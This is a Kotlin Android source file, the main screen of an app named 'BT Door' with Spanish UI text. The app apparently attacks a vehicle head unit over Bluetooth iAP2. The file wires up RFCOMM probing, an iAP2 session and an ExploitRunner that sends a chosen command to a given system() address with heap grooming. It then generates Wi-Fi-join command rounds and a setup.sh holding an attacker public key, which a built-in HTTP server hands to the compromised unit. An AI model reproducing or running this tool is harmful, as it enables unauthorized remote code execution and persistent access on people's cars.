package com.toyobaru.btdoor

import android.app.Activity
import android.annotation.SuppressLint
import android.bluetooth.BluetoothDevice
import android.content.Intent
import android.os.Bundle
import android.provider.Settings
import android.widget.ArrayAdapter
import android.widget.Button
import android.widget.EditText
import android.widget.Spinner
import android.widget.TextView
import com.toyobaru.btdoor.bt.BtHelpers
import com.toyobaru.btdoor.bt.RfcommLink
import com.toyobaru.btdoor.iap2.ExploitRunner
import com.toyobaru.btdoor.iap2.FtDatagram
import com.toyobaru.btdoor.iap2.Iap2Link
import com.toyobaru.btdoor.iap2.Iap2Session
import com.toyobaru.btdoor.post.HttpScriptServer
import com.toyobaru.btdoor.post.ScriptGen
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.UUID

class MainActivity : Activity() {
    private val ts = SimpleDateFormat("HH:mm:ss.SSS", Locale.US)
    private lateinit var tvLog: TextView
    private lateinit var tvConnStatus: TextView
    private lateinit var tvSessionStatus: TextView
    private lateinit var tvExploitStatus: TextView
    private lateinit var tvRounds: TextView
    private lateinit var tvSetupPreview: TextView
    private lateinit var tvServerLog: TextView
    private lateinit var tvPhoneIps: TextView
    private lateinit var spinnerDevices: Spinner
    private lateinit var etCustomUuids: EditText
    private lateinit var etChannel: EditText
    private lateinit var etHexTx: EditText
    private lateinit var etCommand: EditText
    private lateinit var etSystem: EditText
    private lateinit var etGroom: EditText
    private lateinit var etDataCtrl: EditText
    private lateinit var etAttempts: EditText
    private lateinit var etSsid: EditText
    private lateinit var etPsk: EditText
    private lateinit var etIface: EditText
    private lateinit var etPubkey: EditText
    private lateinit var etPort: EditText
    private lateinit var btnServer: Button

    private lateinit var link: RfcommLink
    private lateinit var session: Iap2Session
    private lateinit var httpServer: HttpScriptServer
    private var sessionActive = false
    private var serverRunning = false
    private var bonded: List<BluetoothDevice> = emptyList()

    private fun log(msg: String) {
        val line = "[${ts.format(Date())}] $msg"
        runOnUiThread {
            val cur = tvLog.text.toString()
            val capped = if (cur.length > 400_000) cur.substring(cur.length - 200_000) else cur
            tvLog.text = capped + line + "\n"
        }
    }

    private fun logRxHex(bytes: ByteArray) {
        log("RX ${bytes.size}B: ${BtHelpers.bytesToHex(bytes)} | ${Iap2Link.describeRaw(bytes)}")
    }

    private fun ui(block: () -> Unit) = runOnUiThread(block)

    @SuppressLint("MissingPermission")
    private fun refreshDevices() {
        val ad = BtHelpers.adapter(this)
        bonded = if (ad != null && ad.isEnabled) {
            try {
                ad.bondedDevices?.toList() ?: emptyList()
            } catch (t: Throwable) {
                log("bondedDevices: ${t.javaClass.simpleName}: ${t.message}")
                emptyList()
            }
        } else {
            emptyList()
        }
        val names = bonded.map { "${it.name ?: "?"} (${it.address})" }
        spinnerDevices.adapter = ArrayAdapter(this, android.R.layout.simple_spinner_item, names)
        log("pareados: ${names.size}")
    }

    private fun selectedDevice(): BluetoothDevice? {
        val i = spinnerDevices.selectedItemPosition
        if (i < 0 || i >= bonded.size) {
            log("selecciona un dispositivo pareado primero")
            return null
        }
        return bonded[i]
    }

    private fun probeUuids(): List<UUID> {
        val out = ArrayList(BtHelpers.DEFAULT_PROBE)
        val custom = etCustomUuids.text.toString().trim()
        if (custom.isNotEmpty()) {
            for (part in custom.split(",")) {
                val t = part.trim()
                if (t.isEmpty()) continue
                try {
                    out.add(UUID.fromString(t))
                } catch (x: Throwable) {
                    log("UUID custom inválido: $t")
                }
            }
        }
        return out
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)
        tvLog = findViewById(R.id.tv_log)
        tvConnStatus = findViewById(R.id.tv_conn_status)
        tvSessionStatus = findViewById(R.id.tv_session_status)
        tvExploitStatus = findViewById(R.id.tv_exploit_status)
        tvRounds = findViewById(R.id.tv_rounds)
        tvSetupPreview = findViewById(R.id.tv_setup_preview)
        tvServerLog = findViewById(R.id.tv_server_log)
        tvPhoneIps = findViewById(R.id.tv_phone_ips)
        spinnerDevices = findViewById(R.id.spinner_devices)
        etCustomUuids = findViewById(R.id.et_custom_uuids)
        etChannel = findViewById(R.id.et_channel)
        etHexTx = findViewById(R.id.et_hex_tx)
        etCommand = findViewById(R.id.et_command)
        etSystem = findViewById(R.id.et_system)
        etGroom = findViewById(R.id.et_groom)
        etDataCtrl = findViewById(R.id.et_datactrl)
        etAttempts = findViewById(R.id.et_attempts)
        etSsid = findViewById(R.id.et_ssid)
        etPsk = findViewById(R.id.et_psk)
        etIface = findViewById(R.id.et_iface)
        etPubkey = findViewById(R.id.et_pubkey)
        etPort = findViewById(R.id.et_port)
        btnServer = findViewById(R.id.btn_server)

        link = RfcommLink(this) { log(it) }
        session = Iap2Session(link) { log(it) }
        httpServer = HttpScriptServer { log(it) }
        httpServer.onRequest = { entry ->
            ui { tvServerLog.text = tvServerLog.text.toString() + entry + "\n" }
        }
        session.onStateChanged = { s ->
            ui {
                val ft = if (session.ftSessionId < 0) "auto" else Iap2Link.hex2(session.ftSessionId)
                tvSessionStatus.text = "sesión: $s  ftSession=0x$ft"
            }
        }

        // RX: log hex + feed a la sesión si está activa
        link.onBytes = { b ->
            logRxHex(b)
            if (sessionActive) session.feed(b)
        }
        link.onDisconnected = { ui { tvConnStatus.text = "desconectado" } }

        val perms = BtHelpers.runtimePermissionsToRequest()
        if (perms.isNotEmpty() && !BtHelpers.hasBtPermissions(this)) {
            requestPermissions(perms, 1)
        }

        refreshDevices()
        tvPhoneIps.text = "IPs del teléfono: " + BtHelpers.ipv4List().joinToString(", ")

        findViewById<Button>(R.id.btn_refresh_devices).setOnClickListener { refreshDevices() }
        findViewById<Button>(R.id.btn_pair_settings).setOnClickListener {
            try {
                startActivity(Intent(Settings.ACTION_BLUETOOTH_SETTINGS))
            } catch (t: Throwable) {
                log("ajustes BT: ${t.message}")
            }
        }
        findViewById<Button>(R.id.btn_listen_caff).setOnClickListener {
            Thread {
                val ok = link.listen(BtHelpers.UUID_IAP2_ACC, "iAP2-acc")
                ui { tvConnStatus.text = if (ok) "escuchando …cacaff" else "listen falló (ver log)" }
            }.start()
        }
        findViewById<Button>(R.id.btn_listen_cafe).setOnClickListener {
            Thread {
                val ok = link.listen(BtHelpers.UUID_IAP2_DEV, "iAP2-dev")
                ui { tvConnStatus.text = if (ok) "escuchando …cafe" else "listen falló (ver log)" }
            }.start()
        }
        findViewById<Button>(R.id.btn_probe_uuids).setOnClickListener {
            val dev = selectedDevice() ?: return@setOnClickListener
            val uuids = probeUuids()
            Thread {
                link.probe(dev, uuids)
                ui { tvConnStatus.text = "sonda terminada — reconecta con el UUID ganador" }
            }.start()
        }
        findViewById<Button>(R.id.btn_connect_channel).setOnClickListener {
            val dev = selectedDevice() ?: return@setOnClickListener
            val ch = etChannel.text.toString().toIntOrNull()
            if (ch == null) {
                log("canal inválido")
                return@setOnClickListener
            }
            Thread {
                val ok = link.connectChannelHidden(dev, ch)
                ui { tvConnStatus.text = if (ok) "conectado canal $ch" else "falló canal $ch" }
            }.start()
        }
        findViewById<Button>(R.id.btn_disconnect).setOnClickListener {
            link.close()
            sessionActive = false
            ui { tvConnStatus.text = "desconectado" }
            log("socket cerrado")
        }
        findViewById<Button>(R.id.btn_send_hex).setOnClickListener {
            try {
                val b = BtHelpers.hexToBytes(etHexTx.text.toString())
                val ok = link.send(b)
                log("TX ${b.size}B hex (ok=$ok): ${BtHelpers.bytesToHex(b)}")
            } catch (t: Throwable) {
                log("hex inválido: ${t.message}")
            }
        }
        findViewById<Button>(R.id.btn_send_detect).setOnClickListener {
            val ok = link.send(Iap2Link.DETECT_MARKER)
            log("TX DETECT FF 55 02 00 EE 10 (ok=$ok)")
        }
        findViewById<Button>(R.id.btn_start_session).setOnClickListener {
            if (!link.running) log("AVISO: sin socket RFCOMM conectado — la sesión no tendrá pipe")
            val dc = etDataCtrl.text.toString().trim().removePrefix("0x").removePrefix("0X")
                .toIntOrNull(16)
            if (dc != null && dc in 0..255) {
                session.dataControl = dc
                log("dataControl DATA = 0x${Iap2Link.hex2(dc)}")
            } else {
                log("dataControl hex inválido ('$dc') — se mantiene 0x${Iap2Link.hex2(session.dataControl)}")
            }
            sessionActive = true
            session.start()
        }
        findViewById<Button>(R.id.btn_stop_session).setOnClickListener {
            sessionActive = false
            session.stop()
        }
        findViewById<Button>(R.id.btn_run_exploit).setOnClickListener { runExploit() }
        findViewById<Button>(R.id.btn_gen_rounds).setOnClickListener { genRounds() }
        findViewById<Button>(R.id.btn_gen_setup).setOnClickListener { genSetup() }
        btnServer.setOnClickListener { toggleServer() }
        findViewById<Button>(R.id.btn_clear_log).setOnClickListener { tvLog.text = "" }
        log("BT Door listo — permisos BT OK=${BtHelpers.hasBtPermissions(this)}")
    }

    private fun runExploit() {
        val cmd = etCommand.text.toString()
        FtDatagram.validateCommand(cmd)?.let {
            tvExploitStatus.text = "comando inválido: $it"
            return
        }
        val sysHex = etSystem.text.toString().trim().removePrefix("0x").removePrefix("0X")
        val sys = try {
            sysHex.toLong(16)
        } catch (t: Throwable) {
            tvExploitStatus.text = "&system hex inválido"
            return
        }
        val groom = etGroom.text.toString().toIntOrNull() ?: 200
        val attempts = etAttempts.text.toString().toIntOrNull() ?: 3
        if (session.state != Iap2Session.State.NORMAL) {
            tvExploitStatus.text = "sesión no NORMAL (${session.state}) — inicia la sesión iAP2 primero"
            return
        }
        tvExploitStatus.text = "ejecutando…"
        val cfg = ExploitRunner.Config(
            command = cmd, systemAddr = sys, groomCount = groom, attempts = attempts
        )
        ExploitRunner(session) { log(it) }.run(cfg) { outcome ->
            val msg = when (outcome) {
                is ExploitRunner.Outcome.LinkNotNormal -> "ABORT: sesión ≠ NORMAL"
                is ExploitRunner.Outcome.CommandInvalid -> "ABORT: comando inválido: ${outcome.reason}"
                is ExploitRunner.Outcome.BadConfig -> "ABORT: ${outcome.reason}"
                is ExploitRunner.Outcome.Fired ->
                    "DISPARADO: ${outcome.attemptsUsed} intentos, ${outcome.datagrams} datagramas " +
                        "(tids ${outcome.tids}) — comprueba oráculos (DLT/hotspot/HTTP)"
            }
            ui { tvExploitStatus.text = msg }
            log("exploit: $msg")
        }
    }

    private fun wifiCfgFromUi(): ScriptGen.WifiConfig? {
        val ssid = etSsid.text.toString()
        val psk = etPsk.text.toString()
        val iface = etIface.text.toString().ifEmpty { "mlan0" }
        val ips = BtHelpers.ipv4List()
        val ip = ips.firstOrNull()
        if (ip == null) {
            log("sin IP del teléfono — activa WiFi/hotspot primero")
            return null
        }
        val port = etPort.text.toString().toIntOrNull() ?: ScriptGen.DEFAULT_PORT
        return ScriptGen.WifiConfig(ssid, psk, iface, ip, port)
    }

    private fun genRounds() {
        val cfg = wifiCfgFromUi() ?: return
        val rounds = ScriptGen.wifiJoinRounds(cfg)
        val sb = StringBuilder()
        rounds.forEachIndexed { i, r ->
            val err = ScriptGen.checkCmd(r)
            sb.append("R").append(i + 1).append(" [").append(r.length).append(" chars] ")
                .append(if (err == null) "OK\n" else "EXCEDE: $err\n")
                .append("  ").append(r).append("\n")
        }
        ScriptGen.validateRounds(rounds)?.let { sb.append("AVISO: ").append(it).append("\n") }
        sb.append("Nota: cada round = un system() ≤55 chars; el re-trigger multiround " +
            "en la misma sesión viva es [GAP banco E.4].")
        tvRounds.text = sb.toString()
        httpServer.wifiScript = { ScriptGen.wifiScript(cfg) }
        log("rounds wifi-join generados (ip=${cfg.phoneIp} port=${cfg.port} iface=${cfg.iface})")
    }

    private fun genSetup() {
        val pk = etPubkey.text.toString().trim()
        ScriptGen.validatePubkey(pk)?.let {
            tvSetupPreview.text = "pubkey inválida: $it"
            return
        }
        val cfg = wifiCfgFromUi() ?: ScriptGen.WifiConfig("", "", "mlan0", "192.168.1.1")
        try {
            val sh = ScriptGen.setupSh(cfg, pk)
            tvSetupPreview.text = sh
            httpServer.setupScript = { sh }
            log("setup.sh generado (${sh.length} chars) — el servidor lo sirve en /setup.sh")
        } catch (e: IllegalArgumentException) {
            tvSetupPreview.text = "error: ${e.message}"
        }
    }

    private fun toggleServer() {
        if (serverRunning) {
            httpServer.stop()
            serverRunning = false
            btnServer.text = "Servidor ON"
        } else {
            val port = etPort.text.toString().toIntOrNull() ?: ScriptGen.DEFAULT_PORT
            if (httpServer.start(port)) {
                serverRunning = true
                btnServer.text = "Servidor OFF"
                tvServerLog.text = "oráculo: peticiones HTTP de la HU ↓\n"
            }
        }
    }
}
